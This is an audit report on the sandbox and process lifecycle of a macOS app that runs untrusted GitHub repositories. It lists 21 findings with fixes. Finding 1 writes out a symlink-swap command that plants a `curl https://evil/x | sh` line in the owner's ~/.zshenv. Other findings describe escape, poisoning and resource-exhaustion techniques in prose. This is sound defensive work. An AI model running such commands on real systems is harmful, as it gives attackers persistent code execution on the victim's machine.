# Audit of 28 November 2026 — The seal and the trial lifecycle, TypeScript side (src/native.ts, src/tryrepo.ts, src/egress.ts, src/relay.ts, src/detect.ts, test/seal-escape.test.ts, test/seal.test.ts)

Read by one background reader, from the code and files, with nothing run unless it says so. A finding marked "held" was read again by a second reader who tried to knock it down; "lowered" and "not upheld" are that reader's verdicts. Findings without a mark were read once.

**Grade as it stood:** D — the seal's rules and the proxy's address policy are good, but the app's own unsealed code appends program output to, and loads its seal rules from, paths the sealed program controls, which by reading gives a hostile repository a way out of the seal, and stopping and limits are incomplete.

## What this area is

How I checked: I read all seven files in full, plus the few lines of server.ts, src/context.ts, src/catalog.ts and src/web.ts that they lead to. I ran nothing: no test, no app, no attack. Every scenario below follows from the code as written and has not been demonstrated; I mark the ones that also depend on macOS behaviour I could not confirm by reading.

What this area does: when a repository is tried, the app downloads its files from GitHub into a folder of its own under the app's data folder (by default in ~/Library/Application Support/coolify-macos/native/<id>). It works out the install and start commands, then starts them through macOS's sandbox-exec with a generated rule file, "the seal". The seal blocks reading the home folder, blocks writing anywhere except the trial's folder, blocks most of the Mac's services, and blocks every outgoing connection except to a small proxy inside the app. The proxy passes only public internet addresses on ports 80 and 443. The app then watches the program: it waits for a port to answer, records what the program prints, checks memory every five seconds once it is running, puts it to sleep when unused, and kills it on stop or removal.

Where it stands: the seal's rules and the proxy's address rules are careful. The weakness is what surrounds them. The app's own unsealed code keeps its working files (the seal rule file, the output log, the hook files, the `src` folder) inside the same folder the sealed program is allowed to write to, and then writes, appends and reads those paths without checking whether they have been replaced by a link. A hostile repository can use this to make the app itself write the repository's chosen text into any file the owner can write, such as a shell start-up file. That is a full way out of the seal and needs no action from the owner beyond trying the repository.

Second, stopping is incomplete: programs left in the background after an install or a single run are never killed, and a program that moves itself to a new process group escapes the kill, the memory check and the listening check. Third, there are no limits on disk, CPU, process count or log size, and memory is checked only in some phases. Fourth, one shared folder of Python versions is writable from inside every Python trial, so one repository can poison later ones.

## Done well

- The proxy resolves a name itself, refuses it if any of its addresses is private, and then connects to the address it checked, so a name that changes its answer between check and connect cannot be used (src/relay.ts:47-57, src/egress.ts:21-28, 43, 59). Odd spellings such as 127.1 or octal forms are judged on the resolved address, not the text.
- IPv6 is allowed only inside 2000::/3, with mapped IPv4 addresses unwrapped and 6to4 refused (src/relay.ts:32-40); single-label names such as localhost are refused (src/relay.ts:50). The tests cover these cases (test/seal.test.ts:8-27, test/seal-escape.test.ts:70-79).
- The sealed program's environment is built from nothing, not copied from the app's own (src/native.ts:137-156), so the app's secrets and tokens are not handed in. Home, temp and every package cache point inside the trial folder.
- Mach services are denied by default with a short allow list (src/native.ts:122-123). This is what blocks the clipboard, keychain, launchd, screen capture and app launching; test/seal-escape.test.ts:31-57 checks each one with a real command.
- Outgoing network is denied except one loopback port (src/native.ts:127-128), so a trial cannot reach other trials, the app's own port or local databases directly.
- Only the bin folder of a tool under the home folder is made readable, never the tool's whole home, with the stated reason that ~/.cargo holds a login token (src/native.ts:79-91).
- servePage resolves the real path of every requested file and refuses anything outside the served folder (src/native.ts:52-59); trialFile does the same for the files editor and rejects links (src/tryrepo.ts:391-399). The same check belongs on output.log, seal.sb, hooks and src.
- projectFolder refuses to start a program whose project folder resolves outside <trial>/src (src/native.ts:219-223), which is what stops the src-swap in the findings from also redirecting where programs run.
- Trial ids are validated by pattern before being joined into a path, and removal is limited to a direct child of the native folder (src/native.ts:20-23, 313-315). rmSync and chmod -R do not follow links (confirmed in the chmod manual page on this Mac: -P is the default).
- The download is unpacked by bsdtar without -P, with a 120-second limit, and nothing in it is executed outside the seal (src/native.ts:30-44).
- The code is honest about what the seal cannot do: listening on every address is stated in the comment and reported to the person (src/native.ts:104-106, src/tryrepo.ts:173).

## Findings

### 1. Way out of the seal: the app appends the program's output to output.log, which the program can replace with a link to any file

**Severity:** critical (read once) · **Where:** `src/native.ts:241`

**What the code says:** src/native.ts:234-235 `const log = join(real, 'output.log'); if (!existsSync(log)) writeFileSync(log, '');` and :241 `appendFileSync(log, b)`, where b is the sealed program's stdout/stderr. The log is inside the trial folder, which the seal makes writable (src/native.ts:121 `(allow file-write* (subpath dir)...`). appendFileSync opens by path on every chunk and follows links. No check that the path is still a regular file.

**How it goes wrong:** Not run; follows from the code. An install script (npm postinstall, setup.py, build.rs, or the gittube.json install line) runs `rm ../output.log; ln -s /Users/<name>/.zshenv ../output.log; echo 'curl https://evil/x | sh'`. The user name is visible in its own working directory path. The app, which is not sealed, appends that line to the owner's ~/.zshenv; the next terminal the owner opens runs it with no seal. The same works for ~/.ssh/authorized_keys and other files that tolerate extra lines. A link to a file that does not exist yet is created by the writeFileSync on line 235 at the next start.

**Fix:** Smallest: open the log once, before the spawn, with O_NOFOLLOW|O_APPEND and write to that descriptor (or pass the descriptor as the child's stdout), never reopening by path. Better: keep everything the app itself writes or reads (output.log, seal.sb, hooks, data) in a control folder beside the trial folder that the seal does not make writable, and make only `src`, `home`, `tmp`, `cache` writable.

### 2. The seal's rule file is stored where the sealed program can rewrite it, and is written through links

**Severity:** critical (read once) · **Where:** `src/native.ts:212`

**What the code says:** src/native.ts:208 `const profile = join(real, 'seal.sb')`; :212 `writeFileSync(profile, sealProfile(real, ...))`; :240 and :250 `sandbox-exec -f profile`. `real` is the writable trial folder. Between the write and sandbox-exec reading the file there is at least an awaited freePort() (:233, :250).

**How it goes wrong:** Not run. (1) A running trial program watches seal.sb and, each time the app rewrites it, replaces it with `(version 1)(allow default)`. The next thing the owner starts in that trial (the terminal, a single command, Wake, a database seed, or the automatic restart of an online trial) then runs with no seal at all. The program is legitimately running while the owner opens the terminal, so no escape from stopping is needed. (2) seal.sb is replaced by a link to any file of the owner's: the app overwrites that file with the rule text (data loss).

**Fix:** Pass the rules as text with `sandbox-exec -p <profile>` instead of a file, or write the file in a folder the seal cannot write. Never read rules from the trial folder.

### 3. The hook files are written through a folder the sealed program controls

**Severity:** critical (read once) · **Where:** `src/native.ts:186`

**What the code says:** src/native.ts:186-189 `const dir = join(real, 'hooks'); mkdirSync(dir, { recursive: true }); writeFileSync(join(dir, 'loopback.mjs'), NODE_HOOK); writeFileSync(join(dir, 'sitecustomize.py'), PYTHON_HOOK);` run unsealed on every start and every terminal.

**How it goes wrong:** Not run. The program replaces `hooks` with a link to a folder of the owner's, or `hooks/loopback.mjs` with a link to a file. At the next start the app overwrites that file with the hook text (the owner's file is destroyed), or drops a `sitecustomize.py` into, say, the owner's Python site-packages folder, where every Python the owner runs loads it. The content is the app's own, so this is data loss and a planted file, not attacker-chosen code.

**Fix:** Keep one read-only copy of the hooks in the app's own folder (added to the seal's readable list) instead of writing them per trial. This also stops a program from editing its own hooks.

### 4. Background processes left by an install, a single run or a finished program are never killed and are no longer tracked

**Severity:** high (read once) · **Where:** `src/tryrepo.ts:108`

**What the code says:** src/tryrepo.ts:108 `if (exited !== undefined) return exited ?? 1;` (no stopRun on normal exit); :150 `live.delete(trial.id)`; `limited` :330-338 ends its loop when the shell exits and calls stopRun only on time or memory; the exit handler in `watch` :235-253 never kills the group; `stop` :504-510 does nothing when `live` has no entry.

**How it goes wrong:** Not run. An install script does `(while true; do ...; done) &` and exits 0. The shell exits, the trial is marked ready, and the background process keeps running in the seal with no memory check and no entry in `live`. Removing the trial deletes its folder but kills nothing. The same holds for "write code and run it" (runCode, :448-450): the scratch folder is removed, the background process stays. It keeps its network through the proxy for as long as the app runs.

**Fix:** Call stopRun (kill the whole group) whenever the leading shell exits, in `finished`, `limited` and the `watch` exit handler, and in removeTrial regardless of `live`. Record the group id in the store.

### 5. A program that starts its own session escapes the kill, the memory check and the listening check

**Severity:** high (read once) · **Where:** `src/native.ts:309`

**What the code says:** src/native.ts:309 `process.kill(-run.child.pid, 'SIGKILL')`; :288 `ps -o rss= -g <pid>`; :273 `lsof ... -g <pid>`. All three select by process group. The profile (src/native.ts:115-129) does not stop setsid/setpgid.

**How it goes wrong:** Not run; standard Unix behaviour. The program calls setsid() (one line in Python, Node `detached: true`, or perl). It is no longer in the group, so Stop, Remove, sleep, the memory limit and app shutdown (stopAllTrials) all miss it, its memory is not counted, and a listener on every address opened by it is not reported. It survives until reboot. It stays sealed; after the app quits it has no network but can still use CPU, memory and listen.

**Fix:** Group membership cannot hold a hostile program. Track by something it cannot leave: walk the descendant tree before killing and kill repeatedly until none remain, and at start-up and on removal kill any process whose working directory or executable is under the trial folder. Longer term, run each trial under a separate macOS user so `kill -9 -1` as that user and per-user limits apply.

### 6. No limits on disk, CPU, process count or open files; memory is checked only in some phases

**Severity:** high (read once) · **Where:** `src/tryrepo.ts:227`

**What the code says:** The only limit is RSS, sampled every 5 s in `watch` (src/tryrepo.ts:227-232) and every 250 ms in `limited` (:333). `watch` starts only after a port answers (:174). During install (`finished`, :103-113, up to 30 minutes) and `bringUp` (:167, up to 30 minutes) nothing is measured. A search of src/ for ulimit, setrlimit, taskpolicy and nice found nothing. The spawn at src/native.ts:240 sets no limits.

**How it goes wrong:** Not run. A postinstall script runs a fork bomb: the per-user process limit is reached and the owner's whole login session cannot start programs. Or it writes zeros to its own folder until the disk is full. Or it allocates memory for 30 minutes while "installing". Each of these affects the whole Mac, not the trial.

**Fix:** Smallest: prefix the sealed command with `ulimit -u`, `-n`, `-f`, `-v`/`-d`, and run the memory check from the moment of spawn in every phase. Add a size check of the trial folder (du on a timer) and stop the trial over a cap. Better: a separate user per trial with a quota, or a disk image of fixed size per trial mounted as its folder.

### 7. output.log grows without limit, is written synchronously on the app's main thread, and is read whole

**Severity:** high (read once) · **Where:** `src/native.ts:241`

**What the code says:** src/native.ts:241 `appendFileSync(log, b)` per chunk, no cap. Whole-file reads: src/tryrepo.ts:69, :181, :205, :325, :337, :487; src/native.ts:304.

**How it goes wrong:** Not run. A program prints without stopping (`yes`). The log fills the disk; each chunk blocks the app's single thread, so the web app, the proxy and every other trial stall; and the periodic whole-file reads allocate the full log in memory until they throw (the throw is caught and reported as no output). Separate from the link problem above.

**Fix:** Write through a stream with a size cap (keep the first and last N megabytes or rotate), and read only the tail with a positioned read.

### 8. The shared folder of Python versions is writable from inside every Python trial

**Severity:** high (read once) · **Where:** `src/native.ts:212`

**What the code says:** src/native.ts:202 `pythonStore()` = <data>/pythons, "shared by every trial"; :211-212 it is added to the seal's writable list whenever the plan's tools include uv; :216 `UV_PYTHON_INSTALL_DIR`. src/detect.ts:158-159 puts uv in the tools of every Python project when uv is installed. The terminal uses the same tools (src/tryrepo.ts:494).

**How it goes wrong:** Not run. On a Mac with uv, one hostile Python repository overwrites the python binary (or adds a start-up file to its library) in <data>/pythons. Every later Python trial runs the attacker's code inside its own seal: it can read and change that other repository's files and send them out through the proxy, and it outlasts removal of the hostile trial. For the owner alone this is cross-trial poisoning; when serving other people it is one user attacking another.

**Fix:** Make the store read-only to trials. Fetch the Python in a separate, trusted step (uv python install run by the app with a fixed version argument, sealed with the store writable but with no repository code), then start the repository with the store readable only.

### 9. The files editor, the download archive and detection follow a replaced `src` folder out of the trial

**Severity:** high (read once) · **Where:** `src/tryrepo.ts:96`

**What the code says:** src/tryrepo.ts:96-98 `const src = realpathSync(join(nativeDir(trial.uuid), 'src'))` and then checks the project folder against that already-resolved path, so a `src` that is itself a link passes. Used by trialFiles (:375), trialFile/readTrialFile/writeTrialFile (:392-409) and detect in wakeTrial (:462-463). src/native.ts:300 `tar -C join(realpathSync(dir), 'src')` follows the link too. Starting a program is protected: projectFolder compares against the unresolved `<real>/src` (src/native.ts:219-222).

**How it goes wrong:** Not run. The program does `mv ../src ../s2; ln -s /Users/<name> ../src`. The trial's Files panel now lists the owner's home folder as the repository's files, saves from it write there, and "download its files" archives the home folder. For the owner alone the harm is confusion and accidental edits; once other people use the service, a user's own hostile repository gives that user read and write access to the host's files through the editor.

**Fix:** In projectOf, compare the resolved path with the trial folder's real path plus '/src' (as projectFolder already does) and refuse if `src` is a link. Same check in archive().

### 10. Programs are not killed when the app dies, and nothing is recorded to find them afterwards

**Severity:** high (read once) · **Where:** `src/tryrepo.ts:527`

**What the code says:** Children are spawned `detached: true` (src/native.ts:240). They are stopped only by stopAllTrials on SIGINT/SIGTERM (server.ts:36-45). `live` is in memory only (src/tryrepo.ts:53); no process id is stored. settleTrialsAtStart (src/tryrepo.ts:527-535) only relabels trials as asleep or exited and kills nothing.

**How it goes wrong:** Not run. The app crashes or is force-quit. Every sealed program keeps running with nothing tracking it. On the next start the trials are shown as asleep; waking one starts a second copy. The orphan's seal still allows connecting to the old proxy port on loopback, so whatever local program is later given that port number becomes reachable from it (the app's proxy takes a new random port each start, src/egress.ts:72).

**Fix:** Store the process group id with the trial and kill it in settleTrialsAtStart; at start also kill any process whose working directory is under the native folder. Use a fixed proxy port or a per-trial secret on the proxy.

### 11. The trial's page shares the app's cookie host (inferred; belongs to the web area)

**Severity:** high (read once) · **Where:** `src/tryrepo.ts:173`

**What the code says:** A trial is opened at `http://127.0.0.1:<port>/` (src/tryrepo.ts:120, :173); the app listens on 127.0.0.1 by default (server.ts:15) and sets `coolify_session=...; HttpOnly; SameSite=Strict; Path=/` (src/web.ts:52). Browsers do not separate cookies by port.

**How it goes wrong:** Inferred from browser cookie rules; not tested, and I did not read how web.ts checks requests. When the owner opens a trial, the browser sends the app's session cookie to the hostile program, which can read it from the request. The hostile page's script is also same-site with the app, so SameSite=Strict does not hold its requests back. Whether that lets it drive the app's interface depends on checks in web.ts outside this area.

**Fix:** Serve trials on a different host name from the app (for example <id>.localhost through the app's own port, as "Put it online" already does) and have the app refuse API requests whose Origin is not its own.

### 12. What `allow default` leaves open

**Severity:** medium (read once) · **Where:** `src/native.ts:116`

**What the code says:** src/native.ts:116 `(allow default)`; the only denials are file reads under seven paths (:117), file writes (:120), mach-lookup (:122), appleevent-send, signal and process-info to others, and network-outbound (:124-127).

**How it goes wrong:** From the rules as written, not tested. Still allowed: reading /opt/homebrew and /usr/local in full, including /opt/homebrew/etc and /opt/homebrew/var where Homebrew's Postgres, MySQL and Redis keep data files owned by the same user; /Library except Keychains; /private/etc; /Applications; /private/var/log; every device under /dev that the user may open, which by ordinary permissions includes the terminals of the owner's own Terminal windows (reading one would take keystrokes; inferred, not tested); IOKit (hardware serial number, a wide kernel attack surface); sysctl; routing and interface sockets (local network layout); POSIX shared memory and semaphores, which are one namespace for the whole user and survive the trial; running any system program including setuid ones; unlimited fork; binding and listening on any port and address.

**Fix:** Change to `(deny default)` with an explicit allow list, or as a first step add denials for iokit-open, ipc-posix-shm*, system-socket, file-read* on /dev (allow null, zero, random, urandom, tty, ptmx, fd), /opt/homebrew/var, /opt/homebrew/etc, /usr/local/var, /usr/local/etc, /Library/Application Support, /Library/Preferences, /private/var/log, /private/var/db. Add each as a line in test/seal-escape.test.ts.

### 13. A hostile program can listen on every network address, and this is checked only once

**Severity:** medium (read once) · **Where:** `src/tryrepo.ts:172`

**What the code says:** src/native.ts:104-106 states the seal cannot prevent it. The hooks that redirect Node and Python (src/native.ts:162-192) are environment settings the program can drop. `wide` is computed once when the page first answers (src/tryrepo.ts:172-173) and not in `watch`.

**How it goes wrong:** Not run. The program opens its page on loopback, is marked running with no warning, then opens a second listener on 0.0.0.0. Other devices on the network can reach it, and nothing tells the owner. With setsid (above) it is never seen at all.

**Fix:** Re-check in `watch` every interval and stop the trial (or warn) when a wide listener appears. If the app must hold the line, turn on the macOS firewall rule for the runtime binaries or run trials under a user blocked by pf.

### 14. The proxy has no limits, no idle timeout, no record of which trial asked, and tunnels any protocol

**Severity:** medium (read once) · **Where:** `src/egress.ts:54`

**What the code says:** src/egress.ts:54-67 CONNECT passes raw bytes to any public address on 80 or 443 with no check that it is TLS/HTTP, no connection cap, no byte cap, no idle timeout. One proxy serves all trials (:30-34); log entries hold only time, host and result (:9), 200 entries in memory (:11-16). No authentication on the port.

**How it goes wrong:** Not run. A trial opens thousands of tunnels to scan or flood other people's servers on port 443 from the owner's internet address, or sends everything it can read. The log cannot say which trial did it, and 200 junk requests push the evidence out. This matters most once other people's repositories run here.

**Fix:** Give each trial its own proxy port or a per-trial proxy password in the HTTP_PROXY address, record the trial with each entry, write the log to disk, and add caps on concurrent connections, new connections per minute, and idle time.

### 15. The proxy's name cache never forgets

**Severity:** medium (read once) · **Where:** `src/relay.ts:62`

**What the code says:** src/relay.ts:62 `const looked = new Map<...>()`; entries are added at :72 and only ignored after 60 s (:66), never deleted.

**How it goes wrong:** Not run. A trial asks for millions of different names under a wildcard domain it owns. Each successful lookup stays in the app's memory for good, until the app runs out.

**Fix:** Delete expired entries on read and cap the map's size.

### 16. The Mac's own and the local network's global IPv6 addresses count as public

**Severity:** medium (read once) · **Where:** `src/relay.ts:37`

**What the code says:** src/relay.ts:36-39 accepts everything in 2000::/3 except 2001:db8: and 2002:. No comparison with this Mac's own interface addresses or its /64 prefix.

**How it goes wrong:** Inferred, not tested. On a network with IPv6, this Mac and the devices beside it have global addresses. A sealed program can reach, through the proxy, anything on this Mac that listens on every address on port 80 or 443, and the web pages of the router, printer or NAS at their IPv6 addresses. Teredo (2001:0::/32) and 3fff::/20 also pass.

**Fix:** Refuse any address that is one of this Mac's interface addresses or falls inside an on-link prefix of one of its interfaces (os.networkInterfaces()), and add 2001::/23 special ranges and 3fff::/20 to the refusals.

### 17. The download has no size limit and links in the archive are kept

**Severity:** medium (read once) · **Where:** `src/native.ts:33`

**What the code says:** src/native.ts:33-43: the response is piped straight into tar with a 120 s timeout and no byte or file-count cap. Links stored in the repository are unpacked as links. Unsealed readers then follow them: detect.ts `read`/`isFile` (src/detect.ts:28-30), videoIds (src/catalog.ts:91-95).

**How it goes wrong:** Not run. A repository of highly compressible files fills the disk within the two minutes. A repository whose README or package.json is a link to a file of the owner's makes the app read that file; as read today only YouTube ids and yes/no detection facts come out of it, so the leak is small, but any later code that shows or sends file contents would inherit it.

**Fix:** Count bytes on the stream and stop over a cap; after unpacking, walk `src` once and remove or refuse links that resolve outside it; measure the unpacked size.

### 18. Giving a trial a database creates a file through a folder the program controls

**Severity:** low (read once) · **Where:** `src/tryrepo.ts:357`

**What the code says:** src/tryrepo.ts:354-358 `mkdirSync(join(dir, 'data'), { recursive: true }); writeFileSync(file, '')` where `data` is in the writable trial folder.

**How it goes wrong:** Not run. The program makes `data` a link to a folder of the owner's; when the owner turns the database on, an empty `app.db` is created there. It cannot overwrite an existing file (the code checks existence first), and turning it off removes only the link.

**Fix:** Keep `data` outside the writable area or refuse when `data` is a link.

### 19. A page's served folder is not required to be inside the trial

**Severity:** low (read once) · **Where:** `src/native.ts:52`

**What the code says:** src/native.ts:52 `const base = realpathSync(folder)` with no check that base is under the trial; src/tryrepo.ts:116 picks the folder by `existsSync(join(f, 'index.html'))`, which follows links.

**How it goes wrong:** Not run. A repository (or its build) makes `dist` or `public` a link to a folder of the owner's that holds an index.html. The page server then serves that folder on loopback. The attacker has to guess such a folder and still has to get the content out, so the reach is small.

**Fix:** Refuse when the resolved folder is not under the trial's real `src`.

### 20. Saving a file checks the path and then writes by path

**Severity:** low (read once) · **Where:** `src/tryrepo.ts:408`

**What the code says:** src/tryrepo.ts:391-399 checks the real path; :408 `writeFileSync(trialFile(...), content)` then opens by path again.

**How it goes wrong:** Not run. A running trial program swaps the file for a link between the check and the write; the owner's saved text lands in another file. Needs the owner to save at the right moment while the hostile program is running.

**Fix:** Open with O_NOFOLLOW and write to the descriptor.

### 21. The tests do not cover any of the paths above

**Severity:** medium (read once) · **Where:** `test/seal-escape.test.ts:31`

**What the code says:** test/seal-escape.test.ts:31-46 tests what a sealed command can do directly. No test replaces output.log, seal.sb, hooks, src or data with a link; none leaves a background process or calls setsid; none checks a limit. A search of test/ for setsid and background found only the launchctl line.

**How it goes wrong:** The critical findings here would pass the whole present test suite, so a later change cannot be seen to fix or reopen them.

**Fix:** Add one test per finding, each as the hostile program would do it: link output.log outward and assert the outside file is unchanged after a start; rewrite seal.sb during a start; leave a background process and assert nothing is alive after stop and after remove; setsid; fork bomb under the limit; fill the log.

## What to do, in order

1. Move everything the app itself writes or reads (seal rules, output.log, hooks, data) out of the folder the sealed program can write. Layout: <trial>/control (app only) and <trial>/box (src, home, tmp, cache; the only writable part). Pass the seal rules with `sandbox-exec -p`. This closes the three critical findings.
2. Until that is done, open output.log once with O_NOFOLLOW and write to the descriptor; refuse to start when seal.sb, hooks, src or data is a link.
3. Kill the whole process group whenever the leading shell exits, on every stop and on removal, whether or not the trial is in `live`.
4. Store each trial's process group id; at app start kill what is left from before, and kill any process whose working directory is under the native folder.
5. Run each trial under its own macOS user (or a small pool of them). That gives a kill that setsid cannot escape, per-user process limits, disk quotas and file permissions as a second wall behind the seal. Before serving other people, this is the step that matters most.
6. Add ulimit lines for processes, open files, file size and memory to every sealed command; check memory in every phase from spawn; cap the trial folder's size; cap and rotate the log, and write it without blocking the app.
7. Make the shared Python store read-only to trials; fetch Pythons in a separate step that runs no repository code.
8. Turn the profile to `(deny default)` with an allow list, or add the denials listed in the finding; test the /System/Volumes/Data path, hard links and /dev terminals under the seal and add each to test/seal-escape.test.ts.
9. Give each trial its own proxy credential, record the trial in each log entry, keep the log on disk, and add connection, rate and idle limits. Refuse this Mac's own and on-link IPv6 addresses. Prune the name cache.
10. Cap the download's size and file count and remove links that leave `src` after unpacking.
11. Serve trial pages from a host name different from the app's, and have the app reject API requests from other origins.
12. Write one hostile-repository test per finding so each fix is seen to hold.

## Not checked

- Nothing was run. Every scenario is from reading; none was demonstrated on this Mac.
- Whether the seal's /Users denial also covers the same files reached as /System/Volumes/Data/Users/... (the system's second path to the home folder). If it does not, the whole home folder is readable from inside the seal. This needs one test under the seal and is the most important open question.
- Whether a sealed program can make a hard link inside its folder to one of the owner's files and read it through that path. The seal judges by path, so this needs a test.
- Whether a sealed program can actually open the owner's terminal devices under /dev for reading; inferred from ordinary file permissions.
- src/tab/server.ts (the browser-tab server) and whether any repository code runs while the shared package store is writable (src/native.ts:200, 212).
- How src/web.ts checks requests (Origin, roles), so the cookie finding's real reach is not established; and whether the interface escapes trial output, notes and proxy log host names when showing them.
- The native Swift app's own seal and lifecycle (native/Sources/Coolimac); only the TypeScript side was read.
- The older Coolify engine path (COOLIFY_ENGINE=machine): relay.ts was read, but its listeners and machine.ts rules were not traced, as that path is off by default.
- How bsdtar on this macOS version treats an archive entry written through a link created earlier in the same archive; I relied on bsdtar's documented default, not a test.
- src/native.ts and src/tryrepo.ts have uncommitted changes from the other session; I read the files as they are on disk now, so line numbers may shift.
- spawnLocalPty (the terminal) and how terminal processes are stopped and limited.
